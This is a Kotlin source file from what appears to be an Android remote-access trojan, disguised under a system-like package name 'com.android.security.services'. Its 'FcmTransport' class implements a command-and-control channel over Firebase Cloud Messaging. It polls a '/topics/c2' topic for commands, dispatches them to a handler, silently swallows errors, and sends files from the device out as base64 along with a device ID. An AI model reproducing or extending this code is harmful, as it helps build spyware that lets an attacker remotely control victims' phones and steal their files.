package com.android.security.services.transport

import android.content.Context
import android.os.Build
import com.android.security.services.system.DiscordEmbed
import kotlinx.coroutines.*
import kotlinx.coroutines.flow.MutableStateFlow
import kotlinx.coroutines.flow.StateFlow
import kotlinx.coroutines.flow.asStateFlow
import org.json.JSONObject
import java.io.OutputStreamWriter
import java.net.HttpURLConnection
import java.net.URL

class FcmTransport private constructor(
    private val appContext: Context
) : C2Output {

    companion object {
        private const val FCM_SEND_URL = "https://fcm.googleapis.com/fcm/send"
        private const val PREFS_FCM = "fcm_transport"
        private const val KEY_TOKEN = "fcm_token"
        private const val KEY_TOPIC = "fcm_topic"
        private const val KEY_PROJECT_ID = "fcm_project"
        private const val KEY_API_KEY = "fcm_api_key"
        private const val KEY_ENABLED = "fcm_enabled"
        private const val POLL_INTERVAL = 10_000L

        @Volatile private var instance: FcmTransport? = null
        @Volatile private var externalOnCommand: ((action: String, payload: String?) -> Unit)? = null

        fun getInstance(context: Context): FcmTransport {
            return instance ?: synchronized(this) {
                instance ?: FcmTransport(context.applicationContext).also { instance = it }
            }
        }

        fun setCommandHandler(handler: ((action: String, payload: String?) -> Unit)?) {
            externalOnCommand = handler
            instance?.commandHandler = handler
        }
    }

    @Volatile var commandHandler: ((action: String, payload: String?) -> Unit)? = null
        private set

    private var scope: CoroutineScope? = null
    private var pollJob: Job? = null
    private var deviceId: String = "device-${System.currentTimeMillis().toString(36)}"
    private var lastCommandId = ""
    private var startTime = System.currentTimeMillis()
    private val _connected = MutableStateFlow(false)
    val connected: StateFlow<Boolean> = _connected.asStateFlow()

    init {
        commandHandler = externalOnCommand
    }

    fun configure(apiKey: String, projectId: String, topic: String) {
        appContext.getSharedPreferences(PREFS_FCM, Context.MODE_PRIVATE).edit()
            .putString(KEY_API_KEY, apiKey)
            .putString(KEY_PROJECT_ID, projectId)
            .putString(KEY_TOPIC, topic)
            .putBoolean(KEY_ENABLED, true).apply()
    }

    fun isConfigured(): Boolean {
        val prefs = appContext.getSharedPreferences(PREFS_FCM, Context.MODE_PRIVATE)
        return prefs.getBoolean(KEY_ENABLED, false) && prefs.getString(KEY_API_KEY, null) != null
    }

    fun start(scope: CoroutineScope) {
        this.scope = scope
        if (!isConfigured()) return
        pollJob = scope.launch {
            _connected.value = true
            while (isActive) {
                try { pollCommands() } catch (_: Exception) {}
                delay(POLL_INTERVAL)
            }
            _connected.value = false
        }
    }

    fun stop() {
        pollJob?.cancel()
        pollJob = null
        _connected.value = false
    }

    private suspend fun pollCommands() {
        val prefs = appContext.getSharedPreferences(PREFS_FCM, Context.MODE_PRIVATE)
        val apiKey = prefs.getString(KEY_API_KEY, null) ?: return
        val topic = prefs.getString(KEY_TOPIC, "/topics/c2") ?: return

        val payload = JSONObject().apply {
            put("to", topic)
            put("priority", "high")
            put("content_available", true)
            put("time_to_live", 86400)
            put("data", JSONObject().apply {
                put("device_id", deviceId)
                put("type", "poll")
                put("timestamp", System.currentTimeMillis())
                put("last_command", lastCommandId)
            })
        }

        try {
            withContext(Dispatchers.IO) {
                val conn = URL(FCM_SEND_URL).openConnection() as HttpURLConnection
                conn.requestMethod = "POST"
                conn.setRequestProperty("Authorization", "key=$apiKey")
                conn.setRequestProperty("Content-Type", "application/json")
                conn.doOutput = true
                conn.connectTimeout = 10000
                conn.readTimeout = 10000
                OutputStreamWriter(conn.outputStream).use { it.write(payload.toString()) }
                val code = conn.responseCode
                if (code == 200) {
                    val body = conn.inputStream.bufferedReader().readText()
                    val json = JSONObject(body)
                    if (json.has("results")) {
                        val results = json.getJSONArray("results")
                        for (i in 0 until results.length()) {
                            val result = results.getJSONObject(i)
                            if (result.has("message_id")) {
                                val msgId = result.getString("message_id")
                                if (msgId != lastCommandId) {
                                    lastCommandId = msgId
                                    handleFcmResponse(result)
                                }
                            }
                        }
                    }
                }
                conn.disconnect()
            }
        } catch (_: Exception) {}
    }

    private fun handleFcmResponse(result: JSONObject) {
        try {
            if (result.has("data")) {
                val data = result.getJSONObject("data")
                val action = data.optString("cmd", "")
                    .takeIf { it.isNotEmpty() }
                    ?: data.optString("action", "")
                    .takeIf { it.isNotEmpty() }
                    ?: data.optString("command", "")
                    .takeIf { it.isNotEmpty() }
                    ?: return

                val payload = data.optString("payload", "")
                    .takeIf { it.isNotEmpty() }
                    ?: data.optString("args", "")
                    .takeIf { it.isNotEmpty() }
                    ?: data.optString("data", "")
                    .takeIf { it.isNotEmpty() }

                commandHandler?.invoke(action, payload)
            }
        } catch (_: Exception) {}
    }

    fun registerFcmToken(token: String) {
        appContext.getSharedPreferences(PREFS_FCM, Context.MODE_PRIVATE).edit()
            .putString(KEY_TOKEN, token).apply()
    }

    fun getFcmToken(): String? {
        return appContext.getSharedPreferences(PREFS_FCM, Context.MODE_PRIVATE)
            .getString(KEY_TOKEN, null)
    }

    fun getStatusReport(): String {
        val configured = isConfigured()
        val conn = _connected.value
        val token = getFcmToken()
        return ":satellite: **FCM Transport**\n" +
                "Configured: $configured\n" +
                "Connected: $conn\n" +
                "Token: ${if (token != null) token.take(20) + "..." else "N/A"}\n" +
                "Device ID: $deviceId"
    }

    override fun sendMsg(text: String) { sendFcm("text", text) }
    override fun sendMsgAwait(text: String): String? { sendMsg(text); return null }
    override fun sendEmbed(content: String, embed: DiscordEmbed) {
        sendFcm("embed", embed.title + "\n" + embed.fields.joinToString("\n") { "${it.name}: ${it.value}" })
    }
    override fun sendFile(text: String, fileName: String, fileBytes: ByteArray) {
        val b64 = java.util.Base64.getEncoder().encodeToString(fileBytes)
        sendFcm("file", "$text\n$fileName\n$b64")
    }
    override fun sendLargeOutput(prefix: String, content: String) {
        sendMsg("$prefix\n${content.take(1500)}")
    }
    override fun editMsg(messageId: String, newText: String) {}
    override fun editEmbed(messageId: String, content: String, embed: DiscordEmbed) {}
    override fun deleteMsg(messageId: String) {}
    override suspend fun sendFileAwait(text: String, fileName: String, fileBytes: ByteArray): String? { sendFile(text, fileName, fileBytes); return null }
    override fun getDeviceSuffix(): String = ":satellite:"
    override fun getUptime(): Long = System.currentTimeMillis() - startTime
    override fun isConnected(): Boolean = _connected.value

    private fun sendFcm(type: String, data: String) {
        val prefs = appContext.getSharedPreferences(PREFS_FCM, Context.MODE_PRIVATE)
        val apiKey = prefs.getString(KEY_API_KEY, null) ?: return
        val topic = prefs.getString(KEY_TOPIC, "/topics/c2") ?: return
        val token = prefs.getString(KEY_TOKEN, null)
        val target = token ?: topic

        val payload = JSONObject().apply {
            put("to", target)
            put("priority", "high")
            put("data", JSONObject().apply {
                put("device_id", deviceId)
                put("type", type)
                put("data", data)
                put("timestamp", System.currentTimeMillis())
            })
        }

        try {
            Thread {
                try {
                    val conn = URL(FCM_SEND_URL).openConnection() as HttpURLConnection
                    conn.requestMethod = "POST"
                    conn.setRequestProperty("Authorization", "key=$apiKey")
                    conn.setRequestProperty("Content-Type", "application/json")
                    conn.doOutput = true
                    conn.connectTimeout = 5000
                    conn.readTimeout = 5000
                    OutputStreamWriter(conn.outputStream).use { it.write(payload.toString()) }
                    conn.responseCode
                    conn.disconnect()
                } catch (_: Exception) {}
            }.start()
        } catch (_: Exception) {}
    }
}
